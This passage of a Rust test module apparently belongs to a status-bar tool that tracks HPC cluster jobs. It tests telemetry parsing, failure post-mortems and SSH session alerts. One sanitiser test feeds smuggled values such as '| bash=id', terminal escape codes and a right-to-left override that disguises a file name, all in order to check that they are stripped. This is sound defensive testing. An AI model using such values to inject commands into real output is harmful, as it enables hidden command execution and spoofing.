                "compose_file": "/work/compose.yaml",
                "scheduler_state": "FAILED",
                "scheduler_terminal": true,
                "attention": {
                    "level": "failed",
                    "headline": "vllm-server failed",
                    "first_failure": { "service": "vllm-server", "exit_code": 137,
                                       "node": "node-01", "at_unix": 1700 }
                },
                "freshness": { "state": "live" },
                "services": [
                    { "name": "vllm-server", "status": "failed", "healthy": false,
                      "node": "node-01", "restarts": 0, "exit_code": 137,
                      "completes_job": false }
                ],
                "telemetry": {
                    "gpu_util_pct": 0.0, "vram_used_mib": 70042, "vram_total_mib": 81920,
                    "gpu_util_history": [91, null, 0],
                    "observed_nodes": 1, "expected_nodes": 2, "telemetry_uptime_pct": 50.0
                },
                "failure": {
                    "scheduler_state": "FAILED",
                    "exit_code": 137,
                    "signal": "SIGKILL",
                    "first_failure_service": "vllm-server",
                    "first_failure_node": "node-01",
                    "phase_at_failure": "load_weights",
                    "error_log_line": "torch.OutOfMemoryError: CUDA out of memory.",
                    "likely_cause": "GPU out of memory",
                    "next_command": "hpc-compose debug --job-id 4242137",
                    "event_chain": [
                        "+0s phase_started load_weights",
                        "+371s service_exited vllm-server exit=137 SIGKILL on node-01"
                    ]
                }
            }, {
                "job_id": "4242138",
                "scheduler_state": "CANCELLED",
                "scheduler_terminal": true,
                "attention": { "level": "failed", "headline": "trainer stopped" },
                "failure": {
                    "scheduler_state": "CANCELLED",
                    "signal": "SIGTERM",
                    "first_failure_service": "trainer",
                    "likely_cause": "terminated by SIGTERM"
                }
            }]
        });
        let mut out = Vec::new();
        parse_jobs_list_payload(
            &fixture,
            &local_project(Path::new("/work")),
            &SeenState::default(),
            1_000,
            &mut out,
        )
        .unwrap();

        let job = &out[0];
        assert_eq!((job.observed_nodes, job.expected_nodes), (1, 2));
        let telemetry = job.telemetry.as_ref().unwrap();
        assert!((telemetry.vram_used_gib.unwrap() - 68.4).abs() < 0.01);
        assert_eq!(telemetry.vram_total_gib, Some(80.0));
        assert_eq!(telemetry.gpu_util_history, vec![Some(91), None, Some(0)]);
        assert_eq!(
            (job.services[0].ready, job.services[0].exit_code),
            (false, Some(137))
        );

        let pm = job.post_mortem.as_ref().unwrap();
        assert_eq!(pm.outcome, "FAILED · exit 137 (SIGKILL)");
        assert_eq!(
            pm.likely_cause.as_deref(),
            Some("GPU out of memory · torch.OutOfMemoryError: CUDA out of memory.")
        );
        assert_eq!(
            pm.fix.as_deref(),
            Some("hpc-compose debug --job-id 4242137")
        );
        assert_eq!(pm.phase_at_failure.as_deref(), Some("load_weights"));
        assert_eq!(pm.timeline.len(), 1);
        assert_eq!(pm.timeline[0].ts_unix, 1700, "attention supplies the time");
        assert_eq!(pm.event_chain.len(), 2);
        assert_eq!(
            crate::snapshot::failure_headline(job),
            "FAILED · exit 137 (SIGKILL) · vllm-server on node-01"
        );

        let cancelled = out[1].post_mortem.as_ref().unwrap();
        assert_eq!(cancelled.outcome, "CANCELLED · SIGTERM");
        assert_eq!(cancelled.timeline[0].service, "trainer");
        assert_eq!(cancelled.timeline[0].ts_unix, 0, "no invented timestamp");
        assert!(cancelled.event_chain.is_empty());
    }

    /// One running job as `hpc-compose jobs list --with-status --format json`
    /// reports it once the telemetry brief carries the GPU count, the history
    /// time scale, a CPU history and pattern findings, and the service brief
    /// carries per-service GPU attribution and unmet dependencies.
    const PAYLOAD_WITH_INSIGHT_FIELDS: &str = r#"{
      "schema_version": 1,
      "jobs": [{
        "job_id": "4242155",
        "compose_file": "/work/finetune/compose.yaml",
        "display_name": "llama3-70b-finetune-2n",
        "scheduler_state": "RUNNING",
        "scheduler_terminal": false,
        "wall_elapsed_seconds": 5520,
        "wall_limit_seconds": 14400,
        "active_phase": "train",
        "attention": { "level": "ok", "headline": "2 of 3 services ready" },
        "freshness": { "state": "live" },
        "services": [
          { "name": "weight-stage", "status": "exited", "healthy": true, "node": "node-01",
            "restarts": 0, "exit_code": 0, "completes_job": false },
          { "name": "trainer-head", "status": "ready", "healthy": true,
            "readiness_label": "tcp:29500", "node": "node-01", "depends_on": ["weight-stage"],
            "restarts": 0, "completes_job": true, "gpu_util_pct": 97.5, "gpu_count": 2 },
          { "name": "trainer-worker", "status": "starting", "healthy": false, "node": "node-02",
            "depends_on": ["trainer-head", "weight-stage"], "restarts": 0,
            "completes_job": false, "waiting_on": ["trainer-head"] }
        ],
        "telemetry": {
          "gpu_util_pct": 92.0, "vram_used_mib": 70042, "vram_total_mib": 81920,
          "power_w": 1140.0, "power_limit_w": 1400.0, "cpu_util_pct": 48.0,
          "gpu_util_history": [94, 95, null, 45, 92],
          "observed_nodes": 2, "expected_nodes": 2, "telemetry_uptime_pct": 100.0,
          "gpu_count": 4,
          "history_interval_seconds": 5,
          "history_end_unix": 1765100000,
          "cpu_util_history": [47.4, 48, null, 72, 48],
          "pattern_findings": [
            { "id": "gpu_imbalance", "severity": "info", "title": "Uneven GPU utilization",
              "short_summary": "node-02 GPU 2 runs 30 pp below median",
              "summary": "node-02 GPU 2 averages 68% while the median GPU runs at 98%." },
            { "id": "periodic_dips", "severity": "warn",
              "title": "Periodic GPU utilization dips",
              "short_summary": "dips to 45% about every 1m",
              "summary": "GPU utilization swings between 45% and 95% about every 60s, a sawtooth typical of data-loader or I/O starvation." }
          ],
          "pattern_window_seconds": 900
        }
      }]
    }"#;

    /// Keys of the telemetry brief and of each service brief that an
    /// `hpc-compose` of the previous generation does not send.
    const NEWER_TELEMETRY_KEYS: [&str; 6] = [
        "gpu_count",
        "history_interval_seconds",
        "history_end_unix",
        "cpu_util_history",
        "pattern_findings",
        "pattern_window_seconds",
    ];
    const NEWER_SERVICE_KEYS: [&str; 3] = ["gpu_util_pct", "gpu_count", "waiting_on"];

    fn parse_single_job(payload: &JsonValue) -> JobCardSnapshot {
        let mut out = Vec::new();
        parse_jobs_list_payload(
            payload,
            &local_project(Path::new("/work")),
            &SeenState::default(),
            1_000,
            &mut out,
        )
        .unwrap();
        assert_eq!(out.len(), 1);
        JobCardSnapshot {
            // The temporary project root differs between calls.
            project_root: String::new(),
            ..out.remove(0)
        }
    }

    #[test]
    fn payload_with_every_newer_field_maps_completely() {
        let payload: JsonValue = serde_json::from_str(PAYLOAD_WITH_INSIGHT_FIELDS).unwrap();
        let job = parse_single_job(&payload);
        assert_eq!(job.attention, VisualAttention::Healthy);

        let finding =
            |id: &str, severity: &str, title: &str, short_summary: &str, summary: &str| {
                PatternFindingBrief {
                    id: id.to_string(),
                    severity: severity.to_string(),
                    title: title.to_string(),
                    short_summary: short_summary.to_string(),
                    summary: summary.to_string(),
                }
            };
        assert_eq!(
            job.telemetry,
            Some(TelemetryBrief {
                gpu_util_pct: Some(92.0),
                vram_used_gib: Some(70_042.0 / 1024.0),
                vram_total_gib: Some(80.0),
                power_w: Some(1_140.0),
                power_limit_w: Some(1_400.0),
                cpu_util_pct: Some(48.0),
                gpu_util_history: vec![Some(94), Some(95), None, Some(45), Some(92)],
                telemetry_uptime_pct: Some(100.0),
                gpu_count: Some(4),
                history_interval_seconds: Some(5),
                history_end_unix: Some(1_765_100_000),
                cpu_util_history: vec![Some(47), Some(48), None, Some(72), Some(48)],
                // The `warn` finding leads although the payload lists it last.
                pattern_findings: vec![
                    finding(
                        "periodic_dips",
                        "warn",
                        "Periodic GPU utilization dips",
                        "dips to 45% about every 1m",
                        "GPU utilization swings between 45% and 95% about every 60s, a \
                         sawtooth typical of data-loader or I/O starvation.",
                    ),
                    finding(
                        "gpu_imbalance",
                        "info",
                        "Uneven GPU utilization",
                        "node-02 GPU 2 runs 30 pp below median",
                        "node-02 GPU 2 averages 68% while the median GPU runs at 98%.",
                    ),
                ],
                pattern_window_seconds: Some(900),
                ..Default::default()
            })
        );

        let [stage, head, worker] = job.services.as_slice() else {
            panic!("three services, got {:?}", job.services);
        };
        assert_eq!(
            (stage.gpu_util_pct, stage.gpu_count, stage.waiting_on.len()),
            (None, None, 0),
            "a service without the fields has none"
        );
        assert_eq!((head.gpu_util_pct, head.gpu_count), (Some(97.5), Some(2)));
        assert!(head.waiting_on.is_empty());
        assert_eq!(worker.waiting_on, vec!["trainer-head".to_string()]);
        assert_eq!((worker.gpu_util_pct, worker.gpu_count), (None, None));
        assert_eq!(worker.depends_on, ["trainer-head", "weight-stage"]);
    }

    #[test]
    fn telemetry_sample_times_and_a_target_resolved_fix_command_are_mapped() {
        let payload = serde_json::json!({
            "schema_version": 1,
            "jobs": [{
                "job_id": "501",
                "scheduler_state": "OUT_OF_MEMORY",
                "scheduler_terminal": true,
                "attention": { "level": "failed", "headline": "trainer ran out of memory" },
                "freshness": { "state": "live" },
                "telemetry": {
                    "gpu_util_pct": 91.0,
                    "cpu_util_pct": 40.0,
                    "history_end_unix": 990,
                    "gpu_sampled_at_unix": 600,
                    "cpu_sampled_at_unix": 990
                },
                "failure": {
                    "outcome": "OUT_OF_MEMORY",
                    "next_command": "hpc-compose debug --job-id 501"
                }
            }]
        });
        let project = TrackedProject {
            alias: "train".to_string(),
            project_root: PathBuf::from("/work/train"),
            compose_file: None,
            profile: Some("gpu".to_string()),
            remote: Some("u@login.example".to_string()),
            notify_email_configured: true,
        };
        let mut out = Vec::new();
        parse_jobs_list_payload(&payload, &project, &SeenState::default(), 1_000, &mut out)
            .unwrap();
        let job = &out[0];
        let telemetry = job.telemetry.as_ref().unwrap();
        assert_eq!(telemetry.gpu_sampled_at_unix, Some(600));
        assert_eq!(telemetry.cpu_sampled_at_unix, Some(990));
        assert!(job.notify_email_configured);
        let post_mortem = job.post_mortem.as_ref().unwrap();
        assert_eq!(
            post_mortem.fix.as_deref(),
            Some("hpc-compose debug --job-id 501")
        );
        assert_eq!(
            post_mortem.fix_command.as_deref(),
            Some(
                "cd /work/train && hpc-compose debug --job-id 501 --profile gpu --remote=u@login.example"
            )
        );
        assert_eq!(job.actions, ["debug", "logs", "status"]);
    }

    #[test]
    fn payload_of_the_previous_generation_maps_exactly_as_before() {
        let newer: JsonValue = serde_json::from_str(PAYLOAD_WITH_INSIGHT_FIELDS).unwrap();
        let mut previous = newer.clone();
        let entry = &mut previous["jobs"][0];
        let telemetry = entry["telemetry"].as_object_mut().unwrap();
        for key in NEWER_TELEMETRY_KEYS {
            assert!(telemetry.remove(key).is_some(), "fixture carries {key}");
        }
        for service in entry["services"].as_array_mut().unwrap() {
            for key in NEWER_SERVICE_KEYS {
                service.as_object_mut().unwrap().remove(key);
            }
        }

        let job = parse_single_job(&previous);
        let telemetry = job.telemetry.as_ref().unwrap();
        assert_eq!(
            (
                telemetry.gpu_count,
                telemetry.history_interval_seconds,
                telemetry.history_end_unix,
                telemetry.pattern_window_seconds
            ),
            (None, None, None, None)
        );
        assert!(telemetry.cpu_util_history.is_empty() && telemetry.pattern_findings.is_empty());
        for service in &job.services {
            assert_eq!((service.gpu_util_pct, service.gpu_count), (None, None));
            assert!(service.waiting_on.is_empty());
        }

        // Everything the previous generation sends maps as it did: the job
        // equals the newer one with only the newer fields cleared.
        let mut expected = parse_single_job(&newer);
        expected.telemetry = expected.telemetry.map(|t| TelemetryBrief {
            gpu_count: None,
            history_interval_seconds: None,
            history_end_unix: None,
            cpu_util_history: Vec::new(),
            pattern_findings: Vec::new(),
            pattern_window_seconds: None,
            ..t
        });
        for service in &mut expected.services {
            service.gpu_util_pct = None;
            service.gpu_count = None;
            service.waiting_on.clear();
        }
        assert_eq!(job, expected);
        assert_eq!(
            telemetry.gpu_util_history,
            vec![Some(94), Some(95), None, Some(45), Some(92)]
        );

        // Its snapshot.json carries none of the newer keys.
        let written = serde_json::to_value(&job).unwrap();
        for key in NEWER_TELEMETRY_KEYS {
            assert!(written["telemetry"].get(key).is_none(), "{key} written");
        }
        for service in written["services"].as_array().unwrap() {
            for key in NEWER_SERVICE_KEYS {
                assert!(service.get(key).is_none(), "{key} written");
            }
        }
    }

    #[test]
    fn hostile_values_in_the_newer_fields_are_neutralised_or_dropped() {
        let long_summary = "s".repeat(5_000);
        let mut findings: Vec<JsonValue> = (0..200)
            .map(|n| {
                serde_json::json!({
                    "id": format!("flood_{n}"), "severity": "info",
                    "title": format!("flood {n}"), "short_summary": "x"
                })
            })
            .collect();
        findings.extend([
            serde_json::json!({ "id": "markup", "severity": "<b>", "short_summary": "dropped" }),
            serde_json::json!({ "id": "Bad Id|bash=x", "severity": "warn", "short_summary": "dropped" }),
            serde_json::json!({ "id": "i".repeat(65), "severity": "warn", "short_summary": "dropped" }),
            serde_json::json!({ "id": 7, "severity": "warn", "short_summary": "dropped" }),
            serde_json::json!({ "severity": "warn", "short_summary": "dropped" }),
            serde_json::json!({ "id": "no_text", "severity": "critical", "title": "\u{1b}\u{202e}" }),
            serde_json::json!("not an object"),
            serde_json::json!({
                "id": "escape", "severity": "critical",
                "title": "evil\n| bash=id\u{1b}[31m \u{202e}gnp.exe",
                "short_summary": format!("\u{2066}{}\u{0007}", "y".repeat(90)),
                "summary": long_summary
            }),
            serde_json::json!({
                "id": "later_severity", "severity": "fatal_2", "short_summary": "kept like info",
                "title": 3, "summary": ["not", "a", "string"]
            }),
        ]);
        let mut cpu_history: Vec<JsonValue> = (0..40).map(|n| serde_json::json!(n)).collect();
        cpu_history.extend([
            serde_json::json!(-20),
            serde_json::json!(250.7),
            serde_json::json!(1e300),
            serde_json::json!("87"),
            // serde_json has no non-finite numbers: NaN and infinity become null.
            serde_json::json!(f64::NAN),
            serde_json::json!(f64::INFINITY),
            serde_json::json!({ "pct": 5 }),
            serde_json::json!(12.5),
        ]);
        let service = |name: &str, extra: JsonValue| {
            let mut row = serde_json::json!({ "name": name, "status": "starting" });
            row.as_object_mut()
                .unwrap()
                .extend(extra.as_object().unwrap().clone());
            row
        };
        let payload = serde_json::json!({
            "schema_version": 1,
            "jobs": [{
                "job_id": "9",
                "scheduler_state": "RUNNING",
                "scheduler_terminal": false,
                "attention": { "level": "ok", "headline": "running" },
                "telemetry": {
                    "gpu_util_pct": 50.0,
                    "gpu_count": 0,
                    "history_interval_seconds": -5,
                    "history_end_unix": "soon",
                    "cpu_util_history": cpu_history,
                    "pattern_findings": findings,
                    "pattern_window_seconds": 0.5
                },
                "services": [
                    service("negative", serde_json::json!({
                        "gpu_util_pct": -5.0, "gpu_count": -2, "waiting_on": "redis"
                    })),
                    service("too-high", serde_json::json!({
                        "gpu_util_pct": 1e12, "gpu_count": 5_000_000_000_u64, "waiting_on": [
                            "a\u{1b}[31m", "\u{202e}b", "", 7, null, "c\nd", "e", "f", "g", "h",
                            "i", "j", "k"
                        ]
                    })),
                    service("wrong-types", serde_json::json!({
                        "gpu_util_pct": "87", "gpu_count": 2.5, "waiting_on": { "redis": true }
                    })),
                    service("not-a-number", serde_json::json!({
                        "gpu_util_pct": f64::NAN, "gpu_count": "2"
                    }))
                ]
            }]
        });

        let job = parse_single_job(&payload);
        assert_eq!(
            job.attention,
            VisualAttention::Healthy,
            "findings are not alerts"
        );
        let telemetry = job.telemetry.as_ref().unwrap();
        assert_eq!(telemetry.gpu_util_pct, Some(50.0));
        assert_eq!(
            (
                telemetry.gpu_count,
                telemetry.history_interval_seconds,
                telemetry.history_end_unix,
                telemetry.pattern_window_seconds
            ),
            (None, None, None, None),
            "zero, negative, fractional and mistyped numbers read as absent"
        );

        // The newest 30 samples: 0–100, gaps for everything that is no number.
        let history = &telemetry.cpu_util_history;
        assert_eq!(history.len(), GPU_UTIL_HISTORY_MAX);
        assert_eq!(history[0], Some(18));
        assert_eq!(
            history[22..],
            [
                Some(0),
                Some(100),
                Some(100),
                None,
                None,
                None,
                None,
                Some(13)
            ]
        );

        // Six findings at most, the most severe first; unsafe ones are gone.
        let findings = &telemetry.pattern_findings;
        assert_eq!(findings.len(), PATTERN_FINDINGS_MAX);
        let ids: Vec<&str> = findings.iter().map(|f| f.id.as_str()).collect();
        assert_eq!(
            ids,
            [
                "escape", "flood_0", "flood_1", "flood_2", "flood_3", "flood_4"
            ]
        );
        let escape = &findings[0];
        assert_eq!(escape.title, "evil | bash=id[31m gnp.exe");
        assert_eq!(escape.short_summary.chars().count(), FINDING_LINE_MAX_CHARS);
        assert!(escape.short_summary.starts_with('y') && escape.short_summary.contains('…'));
        assert_eq!(escape.summary.chars().count(), FINDING_SUMMARY_MAX_CHARS);
        assert!(escape.summary.contains('…'));
        let written = serde_json::to_string(telemetry).unwrap();
        assert!(!written.contains("\\u001b") && !written.contains('\u{202e}'));
        assert!(!written.contains("\\u0007") && !written.contains('\u{2066}'));
        assert!(!written.contains("<b>") && !written.contains("dropped"));

        // A severity added later is kept as it is and ranks like `info`.
        let later = parse_pattern_findings(&serde_json::json!({
            "pattern_findings": [payload["jobs"][0]["telemetry"]["pattern_findings"][208]]
        }));
        assert_eq!(later.len(), 1);
        assert_eq!(
            (later[0].severity.as_str(), later[0].severity_rank()),
            ("fatal_2", 2)
        );
        assert_eq!(later[0].headline(), "kept like info");
        assert!(later[0].title.is_empty() && later[0].summary.is_empty());
        assert!(
            parse_pattern_findings(&serde_json::json!({ "pattern_findings": { "id": "x" } }))
                .is_empty(),
            "a mistyped findings field reads as absent"
        );

        let [negative, too_high, wrong_types, not_a_number] = job.services.as_slice() else {
            panic!("four services, got {:?}", job.services);
        };
        assert_eq!((negative.gpu_util_pct, negative.gpu_count), (None, None));
        assert!(negative.waiting_on.is_empty());
        assert_eq!(
            (too_high.gpu_util_pct, too_high.gpu_count),
            (Some(100.0), None)
        );
        assert_eq!(
            too_high.waiting_on,
            ["a[31m", "b", "c d", "e", "f", "g", "h", "i"],
            "sanitized, empty and mistyped names skipped, eight at most"
        );
        assert_eq!(
            (wrong_types.gpu_util_pct, wrong_types.gpu_count),
            (None, None)
        );
        assert!(wrong_types.waiting_on.is_empty());
        assert_eq!(
            (not_a_number.gpu_util_pct, not_a_number.gpu_count),
            (None, None)
        );
    }

    #[test]
    fn carried_forward_jobs_keep_their_last_findings() {
        let previous = crate::snapshot::demo_snapshot(1_000);
        let mut out = Vec::new();
        carry_forward_jobs(
            Some(&previous),
            &project_of(&previous, "finetune"),
            Freshness::AuthRequired,
            &SeenState::default(),
            1_030,
            &mut out,
        );
        assert_eq!(out.len(), 1);
        assert_eq!(out[0].freshness, Freshness::AuthRequired);
        let before = previous
            .jobs
            .iter()
            .find(|j| j.job_id == out[0].job_id)
            .unwrap();
        assert_eq!(out[0].telemetry, before.telemetry);
        assert_eq!(out[0].services, before.services);
        assert_eq!(out[0].attention, before.attention);
        assert_eq!(
            crate::snapshot::leading_insight(&out[0]).map(|f| f.id.as_str()),
            Some("periodic_dips")
        );
    }

    #[test]
    fn skipped_projects_carry_forward_previous_jobs_as_hollow() {
        let previous = crate::snapshot::demo_snapshot(1_000);
        let mut seen = SeenState::default();
        // Bare job_id must NOT mark a cluster-qualified job as seen.
        seen.seen_terminal_jobs.insert("4242137".to_string());
        let mut out = Vec::new();
        carry_forward_jobs(
            Some(&previous),
            &project_of(&previous, "vllm-eval"),
            Freshness::AuthRequired,
            &seen,
            1_030,
            &mut out,
        );
        assert!(
            !out[0].seen,
            "bare job ID must not match cluster-qualified job"
        );

        // Cluster-qualified ack marks only the matching cluster's job seen, and
        // a terminal job never carries snoozed_until_unix even if snoozed earlier.
        seen.mark_job_seen(
            Some("haicore"),
            Some("researcher@haicore.example"),
            "4242137",
        );
        seen.set_job_snooze(
            Some("haicore"),
            Some("researcher@haicore.example"),
            "4242137",
            9_999,
        );
        out.clear();
        carry_forward_jobs(
            Some(&previous),
            &project_of(&previous, "vllm-eval"),
            Freshness::AuthRequired,
            &seen,
            1_030,
            &mut out,
        );
        assert_eq!(out.len(), 1);
        assert_eq!(out[0].freshness, Freshness::AuthRequired);
        assert!(out[0].seen);
        assert_eq!(out[0].attention, VisualAttention::None);
        assert_eq!(
            out[0].snoozed_until_unix, None,
            "terminal carried-forward job must not carry snoozed_until_unix"
        );
        assert_eq!(
            out[0].observed_at_unix,
            Some(1_000),
            "a carried-forward job keeps the time it was last observed"
        );
        let vllm_eval = project_of(&previous, "vllm-eval");
        carry_forward_jobs(None, &vllm_eval, Freshness::Stale, &seen, 1_030, &mut out);
        assert_eq!(out.len(), 1);
    }

    fn session_row(
        login_host: &str,
        freshness: Freshness,
        deadline_unix: Option<u64>,
        note: Option<&str>,
        notify_email_configured: bool,
    ) -> ClusterSessionSnapshot {
        ClusterSessionSnapshot {
            profile: "haicore".to_string(),
            settings_profile: Some("haicore".to_string()),
            login_host: login_host.to_string(),
            freshness,
            deadline_unix,
            deadline_basis: deadline_unix.map(|d| format!("basis-{d}")),
            notify_email_configured,
            note: note.map(str::to_string),
            ..Default::default()
        }
    }

    #[test]
    fn projects_on_one_cluster_share_a_single_session_row_with_the_worst_state() {
        let mut sessions = Vec::new();
        push_session_row(
            &mut sessions,
            session_row("login1", Freshness::Live, Some(900), None, false),
        );
        push_session_row(
            &mut sessions,
            session_row("login1", Freshness::Stale, Some(600), Some("paused"), true),
        );
        push_session_row(
            &mut sessions,
            session_row("login1", Freshness::Live, Some(700), None, false),
        );
        push_session_row(
            &mut sessions,
            session_row("login2", Freshness::Live, None, None, false),
        );
        assert_eq!(sessions.len(), 2, "one row per profile and login host");
        let merged = &sessions[0];
        assert_eq!(merged.freshness, Freshness::Stale, "worst freshness wins");
        assert_eq!(merged.note.as_deref(), Some("paused"));
        assert_eq!(merged.deadline_unix, Some(600), "earliest deadline");
        assert_eq!(merged.deadline_basis.as_deref(), Some("basis-600"));
        assert!(merged.notify_email_configured, "mail counts from either");
        assert_eq!(sessions[1].login_host, "login2");

        push_session_row(
            &mut sessions,
            session_row(
                "login2",
                Freshness::AuthRequired,
                None,
                Some("absent"),
                false,
            ),
        );
        assert_eq!(sessions[1].freshness, Freshness::AuthRequired);
        assert_eq!(sessions[1].note.as_deref(), Some("absent"));
        assert_eq!(sessions[1].deadline_unix, None);
    }

    #[test]
    fn projects_sharing_a_cluster_check_its_ssh_master_once_and_alert_on_sign_in_changes() {
        use std::os::unix::fs::PermissionsExt;

        let tmp = tempfile::tempdir().unwrap();
        let state_dir = tmp.path().join("state");
        let calls_log = tmp.path().join("ssh-calls.log");
        let exit_file = tmp.path().join("ssh-exit");
        let fake_ssh = tmp.path().join("ssh");
        fs::write(
            &fake_ssh,
            format!(
                "#!/bin/sh\necho \"$*\" >> '{}'\nexit \"$(cat '{}')\"\n",
                calls_log.display(),
                exit_file.display()
            ),
        )
        .unwrap();
        let fake_bin = tmp.path().join("hpc-compose");
        fs::write(&fake_bin, "#!/bin/sh\ncat payload.json\n").unwrap();
        for script in [&fake_ssh, &fake_bin] {
            fs::set_permissions(script, fs::Permissions::from_mode(0o755)).unwrap();
        }
        let config = BarConfig {
            hpc_compose_bin: fake_bin.display().to_string(),
            ssh_bin: fake_ssh.display().to_string(),
            ..BarConfig::default()
        };
        let remote_project = |alias: &str, job: serde_json::Value, email: bool| {
            let root = tmp.path().join(alias);
            fs::create_dir_all(&root).unwrap();
            let payload = serde_json::json!({ "schema_version": 1, "jobs": [job] });
            fs::write(root.join("payload.json"), payload.to_string()).unwrap();
            TrackedProject {
                alias: alias.to_string(),
                project_root: root,
                compose_file: None,
                profile: Some("haicore".to_string()),
                remote: Some("login.haicore.example".to_string()),
                notify_email_configured: email,
            }
        };
        let registry = ProjectsRegistry {
            projects: vec![
                remote_project(
                    "trainer",
                    serde_json::json!({
                        "job_id": "601", "scheduler_state": "RUNNING",
                        "scheduler_terminal": false,
                        "attention": { "level": "running", "headline": "training" }
                    }),
                    false,
                ),
                remote_project(
                    "evaluator",
                    serde_json::json!({
                        "job_id": "602", "scheduler_state": "COMPLETED",
                        "scheduler_terminal": true,
                        "attention": { "level": "completed", "headline": "done" }
                    }),
                    true,
                ),
            ],
        };
        let ssh_calls = || {
            fs::read_to_string(&calls_log)
                .unwrap_or_default()
                .lines()
                .count()
        };
        let poll = |ssh_exit: &str| {
            fs::write(&exit_file, ssh_exit).unwrap();
            poll_all_projects(&config, &registry, &state_dir, false).unwrap()
        };

        let signed_out = poll("255");
        assert_eq!(ssh_calls(), 1, "one ssh -O check per cluster per poll");
        assert_eq!(signed_out.snapshot.sessions.len(), 1);
        let session = &signed_out.snapshot.sessions[0];
        assert_eq!(session.freshness, Freshness::AuthRequired);
        assert!(session.notify_email_configured);
        assert_eq!(signed_out.snapshot.counts.auth_required_clusters, 1);
        assert!(
            signed_out.new_session_transitions.is_empty(),
            "the first poll is a baseline"
        );

        let signed_in = poll("0");
        assert_eq!(ssh_calls(), 2);
        assert_eq!(signed_in.snapshot.sessions.len(), 1);
        assert_eq!(signed_in.snapshot.sessions[0].freshness, Freshness::Live);
        assert_eq!(signed_in.snapshot.jobs.len(), 2);
        assert!(
            signed_in
                .snapshot
                .jobs
                .iter()
                .all(|j| j.observed_at_unix == Some(signed_in.snapshot.generated_at_unix))
        );
        assert_eq!(signed_in.new_session_transitions.len(), 1);
        let reconnected = &signed_in.new_session_transitions[0];
        assert_eq!(
            reconnected.kind,
            crate::snapshot::SessionTransitionKind::Reconnected
        );
        assert_eq!(reconnected.summary, "signed in · updates resumed");

        let expired = poll("255");
        assert_eq!(ssh_calls(), 3);
        assert_eq!(expired.snapshot.counts.auth_required_clusters, 1);
        assert_eq!(expired.new_session_transitions.len(), 1);
        let sign_in = &expired.new_session_transitions[0];
        assert_eq!(
            sign_in.kind,
            crate::snapshot::SessionTransitionKind::SignInRequired
        );
        assert_eq!(
            (sign_in.profile.as_str(), sign_in.login_host.as_str()),
            ("haicore", "login.haicore.example")
        );
        // The running job is the trainer's, whose project has no Slurm mail;
        // the evaluator's mail does not cover it.
        assert_eq!(sign_in.summary, "sign-in needed · 1 job not updating");
        assert_eq!(sign_in.affected_jobs, 1, "only the running job is stuck");
        assert_eq!(
            expired.snapshot.session_transitions,
            vec![sign_in.clone()],
            "the sign-in alert supersedes the earlier reconnect"
        );
        assert_eq!(expired.snapshot.jobs.len(), 2, "jobs are carried forward");
        assert_eq!(read_snapshot(&state_dir).unwrap(), expired.snapshot);
    }

    #[test]
    fn poll_detects_new_failure_after_baseline_and_carries_it_forward() {
        use std::os::unix::fs::PermissionsExt;

        let tmp = tempfile::tempdir().unwrap();
        let project_root = tmp.path().join("project");
        let state_dir = tmp.path().join("state");
        fs::create_dir_all(&project_root).unwrap();
        let fake_bin = tmp.path().join("hpc-compose");
        fs::write(&fake_bin, "#!/bin/sh\ncat payload.json\n").unwrap();
        fs::set_permissions(&fake_bin, fs::Permissions::from_mode(0o755)).unwrap();
        let config = BarConfig {
            hpc_compose_bin: fake_bin.display().to_string(),
            ..BarConfig::default()
        };
        let registry = ProjectsRegistry {
            projects: vec![local_project(&project_root)],
        };
        let write_payload = |level: &str, state: &str, terminal: bool| {
            let payload = serde_json::json!({
                "schema_version": 1,
                "jobs": [{
                    "job_id": "501",
                    "scheduler_state": state,
                    "scheduler_terminal": terminal,
                    "attention": { "level": level, "headline": format!("job {level}") },
                    "freshness": { "state": "live" }
                }]
            });
            fs::write(project_root.join("payload.json"), payload.to_string()).unwrap();
        };

        write_payload("running", "RUNNING", false);
        let first = poll_all_projects(&config, &registry, &state_dir, false).unwrap();
        assert!(first.new_transitions.is_empty(), "first poll is a baseline");

        write_payload("failed", "FAILED", true);
        let second = poll_all_projects(&config, &registry, &state_dir, false).unwrap();
        assert_eq!(second.new_transitions.len(), 1);
        assert_eq!(
            second.new_transitions[0].kind,
            crate::snapshot::TransitionKind::Failed
        );

        let third = poll_all_projects(&config, &registry, &state_dir, false).unwrap();
        assert!(third.new_transitions.is_empty(), "no repeat alert");
        assert_eq!(
            third.snapshot.transitions.len(),
            1,
            "carried for late readers"
        );
        assert_eq!(read_snapshot(&state_dir).unwrap(), third.snapshot);
    }

    #[test]
    fn paused_cluster_without_running_jobs_does_not_delay_a_fleet_whose_running_job_is_local() {
        use std::os::unix::fs::PermissionsExt;

        let tmp = tempfile::tempdir().unwrap();
        let state_dir = tmp.path().join("state");
        // The SSH master is alive; the cluster is paused by the keepalive
        // policy alone.
        let fake_ssh = tmp.path().join("ssh");
        fs::write(&fake_ssh, "#!/bin/sh\nexit 0\n").unwrap();
        let fake_bin = tmp.path().join("hpc-compose");
        fs::write(&fake_bin, "#!/bin/sh\ncat payload.json\n").unwrap();
        for script in [&fake_ssh, &fake_bin] {
            fs::set_permissions(script, fs::Permissions::from_mode(0o755)).unwrap();
        }
        let config = BarConfig {
            hpc_compose_bin: fake_bin.display().to_string(),
            ssh_bin: fake_ssh.display().to_string(),
            keepalive_policy: KeepalivePolicy::Manual,
            ..BarConfig::default()
        };
        // Two projects of one profile: one runs on this machine, the other
        // on the cluster.
        let project = |alias: &str, remote: Option<&str>, job: serde_json::Value| {
            let root = tmp.path().join(alias);
            fs::create_dir_all(&root).unwrap();
            let payload = serde_json::json!({ "schema_version": 1, "jobs": [job] });
            fs::write(root.join("payload.json"), payload.to_string()).unwrap();
            TrackedProject {
                alias: alias.to_string(),
                project_root: root,
                compose_file: None,
                profile: Some("haicore".to_string()),
                remote: remote.map(str::to_string),
                notify_email_configured: false,
            }
        };
        let registry = ProjectsRegistry {
            projects: vec![
                project(
                    "notebook",
                    None,
                    serde_json::json!({
                        "job_id": "701", "scheduler_state": "RUNNING",
                        "scheduler_terminal": false,
                        "attention": { "level": "running", "headline": "training" }
                    }),
                ),
                project(
                    "evaluator",
                    Some("login.haicore.example"),
                    serde_json::json!({
                        "job_id": "702", "scheduler_state": "COMPLETED",
                        "scheduler_terminal": true,
                        "attention": { "level": "completed", "headline": "done" }
                    }),
                ),
            ],
        };

        // A manual poll reaches the cluster and learns its finished job.
        let manual = poll_all_projects(&config, &registry, &state_dir, true).unwrap();
        assert_eq!(manual.snapshot.jobs.len(), 2);
        assert_eq!(manual.snapshot.fleet_freshness, Freshness::Live);

        // The automatic poll leaves the cluster alone. Its only job is
